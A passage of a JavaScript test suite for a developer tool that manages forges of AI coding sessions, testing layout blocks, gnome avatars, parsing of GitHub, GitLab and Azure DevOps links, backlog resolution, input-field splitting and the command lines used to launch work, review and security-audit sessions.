  const layout = JSON.parse(
    readFileSync(
      new URL("../herdr/layouts/forgerdr.json", import.meta.url),
      "utf8",
    ),
  );
  const blockById = (node, id) => {
    if (Array.isArray(node))
      return node.map((each) => blockById(each, id)).find(Boolean);
    if (node === null || typeof node !== "object") return undefined;
    return node.id === id ? node : blockById(Object.values(node), id);
  };
  strictEqual(
    blockById(layout, "sidebar-footer")?.size?.px,
    lanesHeight(0, false) + blockById(layout, "status")?.size?.px,
  );
});

test("the Git panel is a block of the side panel's stack, after Changes", () => {
  const layout = JSON.parse(
    readFileSync(
      new URL("../herdr/layouts/forgerdr.json", import.meta.url),
      "utf8",
    ),
  );
  const nodeById = (node, id) => {
    if (Array.isArray(node))
      return node.map((each) => nodeById(each, id)).find(Boolean);
    if (node === null || typeof node !== "object") return undefined;
    return node.id === id ? node : nodeById(Object.values(node), id);
  };
  const body = nodeById(layout, "panel-body");
  deepStrictEqual(
    body.children.map((child) => child.id),
    ["files", "changes", SIDE_PANEL.git],
  );
  deepStrictEqual(nodeById(layout, SIDE_PANEL.git), {
    content: { mod: "forgerdr", props: { role: "git-panel" } },
    id: "git",
    type: "block",
  });
});

test("a lane's time is its current task's, from the hook's labels, and stops when the task does", () => {
  const lead = { address: "t5" };
  const agent = {
    address: "t8",
    created_ms: 1,
    labels: {
      "forge.parent": "t5",
      "forge.started": "1000",
      "forge.stopped": "61000",
    },
    status: "done",
    status_ms: 999_999,
  };
  const [lane] = lanesOf(lead, [lead, agent], {}, {});
  deepStrictEqual([lane.since, lane.until], [1000, 61000]);
  const [working] = lanesOf(
    lead,
    [lead, { ...agent, status: "working" }],
    {},
    {},
  );
  strictEqual(working.until, undefined);
});

test("a cracked golem breaks its forge's mood after one waiting on the human; a forge with none sleeps", () => {
  deepStrictEqual(forgeState([{ status: "working" }, { status: "cracked" }]), {
    badge: { content: "×", tone: "failed" },
    mood: "error",
  });
  strictEqual(
    forgeState([{ status: "cracked" }, { status: "blocked" }]).mood,
    "needs",
  );
  strictEqual(forgeMood([{ status: "cracked" }]), "cracked · 1 golem");
  strictEqual(forgeMood([]), "asleep · 0 golems");
});

test("a forge's gnome is whole from its key, and the human can rename it", () => {
  const look = gnomeLookOf("/w/api");
  deepStrictEqual(gnomeLookOf("/w/api"), look);
  deepStrictEqual(Object.keys(look).toSorted(), [
    "accessory",
    "beard",
    "colour",
    "eyes",
    "hat",
  ]);
  strictEqual(look.colour, hatColourOf("/w/api"));
  const keys = ["/a", "/b", "/c", "/d", "/e", "/f", "/g", "/h"];
  strictEqual(
    new Set(keys.map((key) => JSON.stringify(gnomeLookOf(key)))).size > 4,
    true,
  );
  strictEqual(nameOf("/w/api", {}), brotherOf("/w/api"));
  strictEqual(
    nameOf("/w/api", { "/w/api": "Brother Vulcan" }),
    "Brother Vulcan",
  );
  strictEqual(nameOf("/w/api", { "/w/api": "  " }), brotherOf("/w/api"));
});

test("the human picks a gnome's parts over the ones its key rolls", () => {
  const rolled = gnomeLookOf("/w/api");
  // No choice, or an empty one, is the key's gnome.
  deepStrictEqual(gnomeLookOf("/w/api", {}), rolled);
  deepStrictEqual(gnomeLookOf("/w/api", { roll: 0 }), rolled);
  // A picked part wins; the others stay the key's.
  const other = PART_OPTIONS.hat.find((hat) => hat !== rolled.hat);
  deepStrictEqual(gnomeLookOf("/w/api", { hat: other }), {
    ...rolled,
    hat: other,
  });
  // A part this version does not know is the key's.
  deepStrictEqual(
    gnomeLookOf("/w/api", { hat: "crown", roll: Number.NaN }),
    rolled,
  );
});

test("a part turns through its options and back round", () => {
  for (const part of Object.values(GNOME_PART)) {
    const options = PART_OPTIONS[part];
    let choice = {};
    const seen = [];
    for (let turn = 0; turn < options.length; turn += 1) {
      choice = turnPart("/w/api", choice, part, 1);
      seen.push(gnomeLookOf("/w/api", choice)[part]);
    }
    deepStrictEqual(seen.toSorted(), [...options].toSorted());
    strictEqual(seen.at(-1), gnomeLookOf("/w/api")[part]);
  }
  const back = turnPart("/w/api", {}, GNOME_PART.colour, -1);
  const options = PART_OPTIONS.colour;
  const at = options.indexOf(gnomeLookOf("/w/api").colour);
  strictEqual(back.colour, options[(at + options.length - 1) % options.length]);
});

test("a re-roll is a new whole gnome, and the human's picks go with the old one", () => {
  const keys = ["/a", "/b", "/c", "/d", "/e", "/f", "/g", "/h"];
  for (const key of keys) {
    const picked = turnPart(key, {}, GNOME_PART.accessory, 1);
    const next = rerolled(key, picked);
    deepStrictEqual(Object.keys(next), ["roll"]);
    strictEqual(next.roll > 0, true);
    strictEqual(
      JSON.stringify(gnomeLookOf(key, next)) !==
        JSON.stringify(gnomeLookOf(key, picked)),
      true,
    );
    deepStrictEqual(gnomeLookOf(key, next), gnomeLookOf(key, next));
  }
  strictEqual(
    rerolled("/a", rerolled("/a", {})).roll > rerolled("/a", {}).roll,
    true,
  );
});

const ORDERS = {
  org: undefined,
  project: "northwind/orders",
  provider: "github",
  repo: "orders",
};
const SHOP = {
  azure_project: "Shop Platform",
  org: "https://dev.azure.com/acme",
  provider: "azure",
  repo: "Check.Out",
};

test("a pasted line is a pull request, an item or skipped", () => {
  deepStrictEqual(linkOf(" https://github.com/northwind/orders/pull/42 "), {
    id: "42",
    kind: "pr",
    project: "northwind/orders",
    provider: "github",
    repo: "orders",
    url: "https://github.com/northwind/orders/pull/42",
  });
  strictEqual(
    linkOf("https://github.com/northwind/orders/issues/31#top").kind,
    "item",
  );
  strictEqual(
    linkOf("https://github.com/northwind/orders/issues/31#top").url,
    "https://github.com/northwind/orders/issues/31",
  );
  deepStrictEqual(
    linkOf("https://gitlab.example.com/shop/web/storefront/-/merge_requests/9"),
    {
      id: "9",
      kind: "pr",
      project: "shop/web/storefront",
      provider: "gitlab",
      repo: "storefront",
      url: "https://gitlab.example.com/shop/web/storefront/-/merge_requests/9",
    },
  );
  strictEqual(linkOf("https://gitlab.com/g/r/-/issues/3").kind, "item");
  deepStrictEqual(
    linkOf(
      "https://dev.azure.com/acme/Shop%20Platform/_git/Check.Out/pullrequest/4242",
    ),
    {
      id: "4242",
      kind: "pr",
      org: "https://dev.azure.com/acme",
      provider: "azure",
      repo: "Check.Out",
      url: "https://dev.azure.com/acme/Shop%20Platform/_git/Check.Out/pullrequest/4242",
    },
  );
  deepStrictEqual(
    linkOf("https://acme.visualstudio.com/Shop/_workitems/edit/1234/"),
    {
      id: "1234",
      kind: "item",
      org: "https://dev.azure.com/acme",
      provider: "azure",
      url: "https://acme.visualstudio.com/Shop/_workitems/edit/1234/",
    },
  );
  deepStrictEqual(linkOf("hello world"), {
    kind: "skip",
    line: "hello world",
    reason: "not a supported URL",
  });
});

test("a link belongs to the forge of its repository; a work item to any Azure forge", () => {
  const link = (url) => linkOf(url);
  strictEqual(
    belongsTo(link("https://github.com/NorthWind/ORDERS/issues/1"), ORDERS),
    true,
  );
  strictEqual(
    belongsTo(link("https://github.com/northwind/other/issues/1"), ORDERS),
    false,
  );
  strictEqual(
    belongsTo(
      link(
        "https://dev.azure.com/acme/Shop%20Platform/_git/check.out/pullrequest/4",
      ),
      SHOP,
    ),
    true,
  );
  strictEqual(
    belongsTo(
      link("https://dev.azure.com/other/X/_git/Check.Out/pullrequest/4"),
      SHOP,
    ),
    false,
  );
  strictEqual(
    belongsTo(link("https://dev.azure.com/other/X/_workitems/edit/4"), SHOP),
    true,
  );
  strictEqual(
    belongsTo(link("https://dev.azure.com/acme/X/_workitems/edit/4"), ORDERS),
    false,
  );
});

const GITLAB = {
  host: "gitlab.example.com",
  project: "shop/web/storefront",
  provider: "gitlab",
  repo: "storefront",
};
const WAY = { dev: true, flow: "manual", where: "worktrees" };

test("a forge's mode, as the sidebar shows it", () => {
  strictEqual(modeKind("openspec:team-specs"), MODE.openspec);
  strictEqual(modeKind("github"), MODE.github);
  strictEqual(modeKind("bogus"), MODE.chat);
  deepStrictEqual(modeLabel({ mode: "chat" }), {
    detail: "designs in the conversation",
    name: "Chat",
  });
  deepStrictEqual(modeLabel({ mode: "openspec" }), {
    detail: "in this repository",
    name: "OpenSpec",
  });
  deepStrictEqual(modeLabel({ mode: "openspec:team-specs" }), {
    detail: "store team-specs",
    name: "OpenSpec",
  });
  deepStrictEqual(
    modeLabel({ ...ORDERS, host: "github.com", mode: "github" }),
    {
      detail: "northwind/orders",
      name: "GitHub",
    },
  );
  deepStrictEqual(
    modeLabel({ ...ORDERS, host: "github.com", mode: "gitlab" }),
    {
      detail: "no project yet",
      name: "GitLab",
    },
  );
  // Work that comes from elsewhere than the code shows both, as the mode dialog does.
  deepStrictEqual(
    modeLabel({
      ...ORDERS,
      backlog: "https://gitlab.com/team/issues",
      host: "github.com",
      mode: "gitlab",
    }),
    { code: "northwind/orders", detail: "team/issues", name: "GitLab" },
  );
  deepStrictEqual(
    modeLabel({
      ...ORDERS,
      backlog: "https://github.com/northwind/orders",
      host: "github.com",
      mode: "github",
    }),
    { detail: "northwind/orders", name: "GitHub" },
  );
  deepStrictEqual(modeLabel({ ...SHOP, backlog: "", mode: "azure" }), {
    detail: "acme/Shop Platform",
    name: "Azure DevOps",
  });
  deepStrictEqual(
    modeLabel({
      ...SHOP,
      backlog: "https://dev.azure.com/other/Backlog",
      mode: "azure",
    }),
    {
      code: "acme/Shop Platform/Check.Out",
      detail: "other/Backlog",
      name: "Azure DevOps",
    },
  );
  deepStrictEqual(
    modeLabel({
      ...SHOP,
      backlog: "https://dev.azure.com/acme/Shop%20Platform",
      mode: "azure",
    }),
    { detail: "acme/Shop Platform", name: "Azure DevOps" },
  );
});

test("the sidebar's foot keeps the first part of each place, its organization or owner", () => {
  deepStrictEqual(
    shortLabel({
      code: "acme/Shop Platform/Check.Out",
      detail: "other/Backlog",
      name: "Azure DevOps",
    }),
    { code: "acme", detail: "other", name: "Azure DevOps" },
  );
  deepStrictEqual(shortLabel({ detail: "northwind/orders", name: "GitHub" }), {
    detail: "northwind",
    name: "GitHub",
  });
  deepStrictEqual(
    shortLabel({ detail: "store team-specs", name: "OpenSpec" }),
    {
      detail: "store team-specs",
      name: "OpenSpec",
    },
  );
});

test("a forge's work comes from its backlog, else from its origin on the mode's provider", () => {
  // Azure DevOps: its repository's project, else the one it names.
  strictEqual(
    backlogOf({ ...SHOP, backlog: "", mode: "azure" }),
    "https://dev.azure.com/acme/Shop%20Platform",
  );
  strictEqual(
    backlogOf({
      ...SHOP,
      backlog: "https://dev.azure.com/other/Back Log",
      mode: "azure",
    }),
    "https://dev.azure.com/other/Back%20Log",
  );
  // GitHub and GitLab: the origin's repository when it is on that provider.
  strictEqual(
    backlogOf({ ...ORDERS, backlog: "", host: "github.com", mode: "github" }),
    "https://github.com/northwind/orders",
  );
  strictEqual(
    backlogOf({ ...ORDERS, backlog: "", host: "github.com", mode: "gitlab" }),
    "",
  );
  strictEqual(
    backlogOf({
      ...ORDERS,
      backlog: "https://gitlab.com/team/issues/",
      host: "github.com",
      mode: "gitlab",
    }),
    "https://gitlab.com/team/issues",
  );
  // Asked for another kind than its mode's, a forge's own backlog is not that kind's.
  strictEqual(
    backlogOf(
      {
        ...SHOP,
        backlog: "https://dev.azure.com/other/Backlog",
        mode: "azure",
      },
      MODE.github,
    ),
    "",
  );
  strictEqual(backlogOf({ mode: "chat", provider: "github" }), "");
  // The backlog /azdo:init keeps wins on Azure DevOps: the azdospec skills work on it.
  const azdo = {
    ...SHOP,
    azdospec_backlog: "https://dev.azure.com/contoso/Back%20Office",
    mode: "azure",
  };
  strictEqual(
    backlogOf({ ...azdo, backlog: "" }),
    "https://dev.azure.com/contoso/Back%20Office",
  );
  strictEqual(
    backlogOf({ ...azdo, backlog: "https://dev.azure.com/other/X" }),
    "https://dev.azure.com/contoso/Back%20Office",
  );
  deepStrictEqual(modeLabel({ ...azdo, backlog: "" }), {
    code: "acme/Shop Platform/Check.Out",
    detail: "contoso/Back Office",
    name: "Azure DevOps",
  });
  strictEqual(
    backlogOf({
      ...ORDERS,
      azdospec_backlog: "https://dev.azure.com/contoso/X",
      host: "github.com",
      mode: "github",
    }),
    "https://github.com/northwind/orders",
  );
});

test("the backlog typed in the mode dialog, as a URL", () => {
  const github = { ...ORDERS, host: "github.com" };
  strictEqual(
    backlogTyped(MODE.github, "team/issues", github),
    "https://github.com/team/issues",
  );
  strictEqual(
    backlogTyped(MODE.gitlab, "shop/web/issues", github),
    "https://gitlab.com/shop/web/issues",
  );
  strictEqual(
    backlogTyped(MODE.gitlab, "shop/issues", { ...GITLAB }),
    "https://gitlab.example.com/shop/issues",
  );
  strictEqual(
    backlogTyped(
      MODE.github,
      " https://github.example.com/team/issues.git/ ",
      github,
    ),
    "https://github.example.com/team/issues",
  );
  // Any URL in the repository or project names it.
  strictEqual(
    backlogTyped(
      MODE.github,
      "https://github.com/team/issues/issues/12",
      github,
    ),
    "https://github.com/team/issues",
  );
  strictEqual(
    backlogTyped(
      MODE.gitlab,
      "https://gitlab.com/shop/web/issues/-/issues/7",
      github,
    ),
    "https://gitlab.com/shop/web/issues",
  );
  strictEqual(backlogTyped(MODE.github, "issues", github), null);
  strictEqual(
    backlogTyped(MODE.github, "https://github.com/team", github),
    null,
  );
  // Azure DevOps: a project by its URL, any URL in it, or org/project.
  strictEqual(
    backlogTyped(
      MODE.azure,
      "https://dev.azure.com/acme/Shop%20Platform",
      SHOP,
    ),
    "https://dev.azure.com/acme/Shop%20Platform",
  );
  strictEqual(
    backlogTyped(
      MODE.azure,
      "https://acme@dev.azure.com/acme/Shop%20Platform/_workitems/edit/12",
      SHOP,
    ),
    "https://dev.azure.com/acme/Shop%20Platform",
  );
  strictEqual(
    backlogTyped(
      MODE.azure,
      "https://acme.visualstudio.com/Shop/_boards",
      SHOP,
    ),
    "https://dev.azure.com/acme/Shop",
  );
  strictEqual(
    backlogTyped(MODE.azure, "acme/Shop Platform", SHOP),
    "https://dev.azure.com/acme/Shop%20Platform",
  );
  strictEqual(backlogTyped(MODE.azure, "acme", SHOP), null);
});

test("a GitHub or GitLab forge's work: its issues by URL or number", () => {
  const rows = workRows(
    "https://github.com/northwind/orders/issues/12\n#15\n  20 \n\nhttps://github.com/northwind/orders/pull/42\nhttps://github.com/x/y/issues/1\nfix the login",
    { ...ORDERS, host: "github.com", mode: "github" },
    WAY,
  );
  deepStrictEqual(
    rows.map((row) => [row.kind, row.label, row.value ?? row.action]),
    [
      ["item", "orders#12", "https://github.com/northwind/orders/issues/12"],
      ["item", "orders#15", "https://github.com/northwind/orders/issues/15"],
      ["item", "orders#20", "https://github.com/northwind/orders/issues/20"],
      ["skip", "orders#42", "a pull request: review it in Review"],
      ["skip", "y#1", "another repository: start it from its forge"],
      ["skip", "fix the login", "not an issue URL or number"],
    ],
  );
  strictEqual(rows[0].action, "worktree · /forgerdr:worktree");
  strictEqual(
    workRows("#7", { ...GITLAB, mode: "gitlab" }, WAY)[0].value,
    "https://gitlab.example.com/shop/web/storefront/-/issues/7",
  );
  // Issues on GitLab for code on GitHub: numbers go to the GitLab project, a GitHub issue is another repository's.
  const split = workRows(
    "#7\nhttps://github.com/northwind/orders/issues/3",
    {
      ...ORDERS,
      backlog: "https://gitlab.example.com/shop/web/storefront",
      host: "github.com",
      mode: "gitlab",
    },
    WAY,
  );
  deepStrictEqual(
    split.map((row) => [row.kind, row.value ?? row.action]),
    [
      ["item", "https://gitlab.example.com/shop/web/storefront/-/issues/7"],
      ["skip", "another repository: start it from its forge"],
    ],
  );
  // An issue given twice starts once.
  strictEqual(
    workRows(
      "#15\nhttps://github.com/northwind/orders/issues/15",
      { ...ORDERS, host: "github.com", mode: "github" },
      WAY,
    ).length,
    1,
  );
});

test("an Azure DevOps forge's work: its work items by URL or id", () => {
  const rows = workRows(
    "1234\nAB#1240\nhttps://dev.azure.com/other/X/_workitems/edit/9\nhttps://github.com/a/b/issues/1",
    { ...SHOP, backlog: "https://dev.azure.com/other/Backlog", mode: "azure" },
    { dev: true, flow: "auto", where: "here" },
  );
  deepStrictEqual(
    rows.map((row) => [row.kind, row.label, row.value ?? row.action]),
    [
      [
        "item",
        "AB#1234",
        "https://dev.azure.com/other/Backlog/_workitems/edit/1234",
      ],
      [
        "item",
        "AB#1240",
        "https://dev.azure.com/other/Backlog/_workitems/edit/1240",
      ],
      ["item", "AB#9", "https://dev.azure.com/other/X/_workitems/edit/9"],
      ["skip", "b#1", "not a work item URL or id"],
    ],
  );
  strictEqual(rows[0].action, "here · /forgerdr:workitem --auto");
});

test("a paste of several items into one field goes a field each, in order", () => {
  deepStrictEqual(
    itemsOf(
      " #12  https://github.com/northwind/orders/issues/15\n#20 | AB#7|\t1234 ",
    ),
    [
      "#12",
      "https://github.com/northwind/orders/issues/15",
      "#20",
      "AB#7",
      "1234",
    ],
  );
  deepStrictEqual(itemsOf("#12"), ["#12"]);
  deepStrictEqual(itemsOf(" | \n "), []);
});

test("what a list of fields starts: its items, the empty fields left out", () => {
  const github = { ...ORDERS, host: "github.com", mode: "github" };
  const fields = [
    "#12",
    "",
    "  https://github.com/northwind/orders/issues/15 ",
    " ",
    "fix",
  ];
  const field = "#12\nhttps://github.com/northwind/orders/issues/15\nfix";
  strictEqual(fieldsText(fields), field);
  deepStrictEqual(
    startLaunches(workRows(fieldsText(fields), github, WAY), WAY, "/p"),
    [
      {
        argv: [
          "claude",
          "/forgerdr:worktree https://github.com/northwind/orders/issues/12 | https://github.com/northwind/orders/issues/15",
        ],
        name: "forgerdr worktree",
      },
    ],
  );
});

test("a field keeps its first item: the rest go a field each, the last one focused", () => {
  // Typed: a separator after an item opens the next field, as Enter does, and what follows is typed there.
  deepStrictEqual(splitField("12 "), { follow: [""], stays: "12" });
  deepStrictEqual(splitField("#12 |"), { follow: [""], stays: "#12" });
  deepStrictEqual(splitField("#12 #"), { follow: ["#"], stays: "#12" });
  // Pasted: one item a field, in order, and an empty one after a list that ends in a separator.
  deepStrictEqual(splitField("#12 #15"), { follow: ["#15"], stays: "#12" });
  deepStrictEqual(splitField("#12\n#15 | AB#7\n"), {
    follow: ["#15", "AB#7", ""],
    stays: "#12",
  });
  // One item stays as it is; separators with no item before them are dropped, with no field opened.
  deepStrictEqual(splitField("#12"), { follow: [], stays: "#12" });
  deepStrictEqual(splitField(" | "), { follow: [], stays: "" });
  deepStrictEqual(splitField(" 12"), { follow: [], stays: "12" });
});

test("the fields a field opens go right after it, in order, so items split in a middle field keep their place", () => {
  /** @param {number[]} ids */
  const fields = (ids) => ids.map((id) => ({ id }));
  deepStrictEqual(
    fieldsAfter(fields([0, 1, 2]), 1, fields([3, 4])).map(({ id }) => id),
    [0, 1, 3, 4, 2],
  );
  deepStrictEqual(
    fieldsAfter(fields([0, 1]), 1, fields([2])).map(({ id }) => id),
    [0, 1, 2],
  );
  deepStrictEqual(
    fieldsAfter(fields([0]), 0, []).map(({ id }) => id),
    [0],
  );
});

test("what was written in chat's box while the forge was read goes to an item mode's fields a line each, whole", () => {
  deepStrictEqual(
    [
      "fix the login form",
      " #12 #15\n\n https://github.com/a/b/issues/3 ",
    ].flatMap(linesOf),
    ["fix the login form", "#12 #15", "https://github.com/a/b/issues/3"],
  );
});

test("a review takes pull requests of any provider, whatever the forge's mode", () => {
  deepStrictEqual(
    reviewRows(
      "https://dev.azure.com/acme/Shop/_git/Check.Out/pullrequest/4242\nhttps://github.com/a/b/pull/3\nhttps://github.com/a/b/issues/3\nhello",
    ).map((row) => [row.kind, row.label, row.action]),
    [
      ["pr", "Check.Out#4242", "review · /forgerdr:review"],
      ["pr", "b#3", "review · /forgerdr:review"],
      ["skip", "b#3", "not a pull request: start it in the work tab"],
      ["skip", "hello", "not a supported URL"],
    ],
  );
});

test("what starts: one session for the work, one tab of reviews", () => {
  const work = [
    ...changeRows(["add-inbox"], {
      dev: true,
      flow: "auto",
      where: "worktrees",
    }),
    ...workRows(
      "#12\nnope",
      { ...ORDERS, host: "github.com", mode: "github" },
      WAY,
    ),
  ];
  deepStrictEqual(work[0], {
    action: "worktree · /forgerdr:worktree --auto",
    kind: "change",
    label: "add-inbox",
    value: "add-inbox",
  });
  deepStrictEqual(
    startLaunches(
      [...work, ...reviewRows("https://github.com/northwind/orders/pull/42")],
      { dev: true, flow: "auto", where: "worktrees" },
      "/p/bin/forge-prompt.sh",
      "forgerdr-dev",
    ),
    [
      {
        argv: [
          "claude",
          "/forgerdr:worktree --auto add-inbox | https://github.com/northwind/orders/issues/12",
        ],
        name: "forgerdr worktree",
      },
      {
        argv: [
          "bash",
          "/p/bin/forge-prompt.sh",
          "review",
          "--mod",
          "forgerdr-dev",
          "https://github.com/northwind/orders/pull/42",
        ],
        name: "forgerdr review",
      },
    ],
  );
  deepStrictEqual(
    startLaunches(
      changeRows(["a"], { dev: true, flow: "manual", where: "here" }),
      { dev: true, flow: "manual", where: "here" },
      "/p",
    ),
    [{ argv: ["claude", "/forgerdr:workitem a"], name: "forgerdr workitem" }],
  );
  deepStrictEqual(startLaunches([], WAY, "/p"), []);
});

test("worktrees start their dev servers unless told not to", () => {
  const off = { dev: false, flow: "auto", where: "worktrees" };
  deepStrictEqual(
    changeRows(["a"], off)[0]?.action,
    "worktree · /forgerdr:worktree --auto --no-dev",
  );
  deepStrictEqual(startLaunches(changeRows(["a"], off), off, "/p"), [
    {
      argv: ["claude", "/forgerdr:worktree --auto --no-dev a"],
      name: "forgerdr worktree",
    },
  ]);
  deepStrictEqual(ideaLaunches(["Lanes overflow"], { ...off, spec: false }), [
    {
      argv: ["claude", "/forgerdr:worktree --auto --no-dev Lanes overflow"],
      name: "forgerdr worktree",
    },
  ]);
  const here = { dev: false, flow: "manual", where: "here" };
  deepStrictEqual(startLaunches(changeRows(["a"], here), here, "/p"), [
    { argv: ["claude", "/forgerdr:workitem a"], name: "forgerdr workitem" },
  ]);
  // Changes read from a parent folder start from it, where the skills find the repository each is in.
  deepStrictEqual(
    startLaunches(changeRows(["add-cart"], here, "/work/mall"), here, "/p"),
    [
      {
        argv: ["claude", "/forgerdr:workitem add-cart"],
        folder: "/work/mall",
        name: "forgerdr workitem",
      },
    ],
  );
});

test("Start work tells what keeps OpenSpec from working in the forge, a line for each kind and text with its fix", () => {
  const ignored = {
    fix: "keep the specs in a store",
    kind: "ignored",
    path: "/work/shop/docs/openspec",
    what: "git ignores it",
  };
  /** @param {string} path */
  const integration = (path) => ({
    fix: "remove .claude/skills/openspec-*",
    kind: "integration",
    path,
    what: "OpenSpec's own Claude integration",
  });
  deepStrictEqual(
    openspecNoteLines(
      [
        integration("/work/shop/api/.claude"),
        ignored,
        integration("/work/shop/web/.claude"),
      ],
      "/work/shop",
    ),
    [
      "api/.claude, web/.claude: OpenSpec's own Claude integration. Fix: remove .claude/skills/openspec-*.",
      "docs/openspec: git ignores it. Fix: keep the specs in a store.",
    ],
  );
  deepStrictEqual(
    openspecNoteLines(
      ["a", "b", "c", "d", "e"].map((repo) =>
        integration(`/work/shop/${repo}/.claude`),
      ),
      "/work/shop",
    ),
    [
      "a/.claude, b/.claude, c/.claude and 2 more: OpenSpec's own Claude integration. Fix: remove .claude/skills/openspec-*.",
    ],
  );
  deepStrictEqual(
    openspecNoteLines([integration("/elsewhere/.claude")], "/work/shop"),
    [
      "/elsewhere/.claude: OpenSpec's own Claude integration. Fix: remove .claude/skills/openspec-*.",
    ],
  );
  deepStrictEqual(openspecNoteLines([], "/work/shop"), []);
});

test("Start work offers to init OpenSpec in the repositories a folder's failure names, and says how the init went", () => {
  const api = { name: "shop-api", path: "/work/shop/shop-api" };
  deepStrictEqual(
    openspecRepos([api, { name: "web" }, "docs", null, { path: "/x" }]),
    [api],
  );
  deepStrictEqual(openspecRepos(undefined), []);
  strictEqual(
    openspecInitLine({
      state: "ready",
      value: { base: "develop", ok: true, ...api, repo: api.path },
    }),
    "OpenSpec is set up in shop-api: commit its new openspec/ on develop.",
  );
  strictEqual(
    openspecInitLine({
      error: "shop-api is on feature/cart, not on its base branch main.",
      fix: "Switch it yourself (git switch main), then init it again.",
      state: "error",
    }),
    "shop-api is on feature/cart, not on its base branch main. Switch it yourself (git switch main), then init it again.",
  );
  strictEqual(
    openspecInitLine({
      error: "openspec init failed in shop-api",
      state: "error",
    }),
    "openspec init failed in shop-api",
  );
  strictEqual(openspecInitLine({ state: "loading" }), "");
  strictEqual(openspecInitLabel("shop-api"), "Init OpenSpec in shop-api");
  strictEqual(
    openspecInitLabel("northwind-customer-portal-backend"),
    "Init OpenSpec in northwind-customer-port…",
  );
});

test("ideas start a spec session each, or one session that works them", () => {
  const ideas = [
    "Remember each pane's zoom | across restarts\nand reset it",
    "Lanes overflow",
  ];
  deepStrictEqual(
    ideaLaunches(ideas, {
      dev: true,
      flow: "manual",
      spec: true,
      where: "here",
    }),
    [
      {
        argv: [
          "env",
          "FORGE_SESSION_TITLE=Remember each pane's zoom / across",
          "claude",
          "/forgerdr:spec Remember each pane's zoom / across restarts and reset it",
        ],
        main: true,
        name: "Remember each pane's zoom / across",
      },
      {
        argv: [
          "env",
          "FORGE_SESSION_TITLE=Lanes overflow",
          "claude",
          "/forgerdr:spec Lanes overflow",
        ],
        main: true,
        name: "Lanes overflow",
      },
    ],
  );
  deepStrictEqual(
    ideaLaunches(ideas.slice(1), {
      dev: true,
      flow: "auto",
      spec: false,
      where: "worktrees",
    }),
    [
      {
        argv: ["claude", "/forgerdr:worktree --auto Lanes overflow"],
        name: "forgerdr worktree",
      },
    ],
  );
  deepStrictEqual(
    ideaLaunches(["  "], {
      dev: true,
      flow: "auto",
      spec: true,
      where: "here",
    }),
    [],
  );
  strictEqual(titleOf("a".repeat(50)), "a".repeat(40));
  strictEqual(titleOf("  short one  "), "short one");
});

test("a forge's checkouts are its spaces in git, each on the branch git last told", () => {
  const space = (id, branch) => ({ branch, folder: `/f/${id}`, id });
  const git = (branch, linked) => ({
    ahead: 0,
    behind: 0,
    branch,
    linked,
    repo: "/f/orders/.git",
  });
  deepStrictEqual(
    checkoutsOf(
      [
        space("orders", "main"),
        space("orders-18", null),
        space("notes", null),
        space("orders-21", "feature/#21-old"),
        space("orders-30", "feature/#30-new"),
      ],
      {
        notes: null,
        orders: git("develop", false),
        "orders-18": git("feature/#18-audit", true),
      },
      (one) => (one.id === "orders-21" ? "" : `/w/${one.id}`),
    ),
    [
      { branch: "develop", folder: "/w/orders", space: "orders" },
      {
        branch: "feature/#18-audit",
        folder: "/w/orders-18",
        space: "orders-18",
      },
      { branch: "feature/#30-new", folder: "/w/orders-30", space: "orders-30" },
    ],
  );
});

test("the checkout picked is the space's given, else the forge's first, else none", () => {
  const checkouts = [
    { branch: "main", folder: "/w/orders", space: "orders" },
    { branch: "feature/#18-audit", folder: "/w/orders-18", space: "orders-18" },
  ];
  strictEqual(pickedCheckout(checkouts, "orders-18"), checkouts[1]);
  strictEqual(pickedCheckout(checkouts, "notes"), checkouts[0]);
  strictEqual(pickedCheckout([], "orders"), undefined);
});

test("a launch's tab opens where it says, else in the main checkout or the space shown", () => {
  const shown = { folder: "/w/orders-18", space: "orders-18" };
  const main = { folder: "/w/orders", space: "orders" };
  const at = { folder: "/w/orders-21", space: "orders-21" };
  deepStrictEqual(
    launchPlace({ argv: [], at, main: true, name: "x" }, shown, main),
    at,
  );
  deepStrictEqual(launchPlace({ argv: [], at, name: "x" }, shown, main), at);
  deepStrictEqual(
    launchPlace({ argv: [], main: true, name: "x" }, shown, main),
    main,
  );
  deepStrictEqual(launchPlace({ argv: [], name: "x" }, shown, main), shown);
  deepStrictEqual(
    launchPlace({ argv: [], folder: "/w", name: "x" }, shown, main),
    { folder: "/w", space: "orders-18" },
  );
});

test("a security audit runs on the checkout picked, with its work item when given", () => {
  const pick = {
    branch: "feature/#18-audit",
    folder: "/w/orders-18",
    space: "orders-18",
  };
  deepStrictEqual(securityRows(pick, ""), [
    {
      action: "security · /forgerdr:security on feature/#18-audit",
      kind: "security",
      label: "orders-18",
      value: "/w/orders-18",
    },
  ]);
  strictEqual(
    securityRows(pick, " #18 ")[0]?.action,
    "security · /forgerdr:security on feature/#18-audit · #18",
  );
  deepStrictEqual(securityRows(undefined, "#18"), [
    {
      action: "no checkout of this forge known on this computer",
      kind: "skip",
      label: "nothing to audit",
    },
  ]);
  deepStrictEqual(
    securityLaunches(pick, " #18 ", "/p/bin/forge-prompt.sh", "forgerdr-dev"),
    [
      {
        argv: [
          "bash",
          "/p/bin/forge-prompt.sh",
          "security",
          "--mod",
          "forgerdr-dev",
          "--cwd",
          "/w/orders-18",
          "--item",
          "#18",
        ],
        at: { folder: "/w/orders-18", space: "orders-18" },
        name: "forgerdr security",
      },
    ],
  );
  deepStrictEqual(securityLaunches(pick, "  ", "/p"), [
    {
      argv: ["bash", "/p", "security", "--cwd", "/w/orders-18"],
      at: { folder: "/w/orders-18", space: "orders-18" },
      name: "forgerdr security",
    },
  ]);
  strictEqual(checkoutName(pick), "orders-18");
  deepStrictEqual(securityLaunches(undefined, "#18", "/p", "forgerdr"), []);
});

const TREE = "/h/.herdr/worktrees/front/fix-#9-crash";

test("a worktree's spaces are those on its folder or inside it, on this machine", () => {
  const space = (id, folder, machine = null) => ({ folder, id, machine });
  deepStrictEqual(
    spacesOn(TREE, [
      space("top", TREE),
      space("in", `${TREE}/src`),
      space("next", `${TREE}-2`),
      space("far", TREE, "box"),
    ]).map((one) => one.id),
    ["top", "in"],
  );
});

test("the panes that close with a worktree: a tab of one by its name, more by each pane's", () => {
  const spaces = [
    {
      id: "sp",
      tabs: [
        { id: "t1", name: "1", named: false, panes: 2 },
        { id: "t2", name: "dev :3001", named: true, panes: 1 },
      ],
    },
  ];
  const panes = [
    { pane: "p1", program: ZSH, tab: "t1", terminal: "a", title: "~/x" },
    { pane: "p2", program: CLAUDE, tab: "t1", terminal: "b", title: "✳ inbox" },
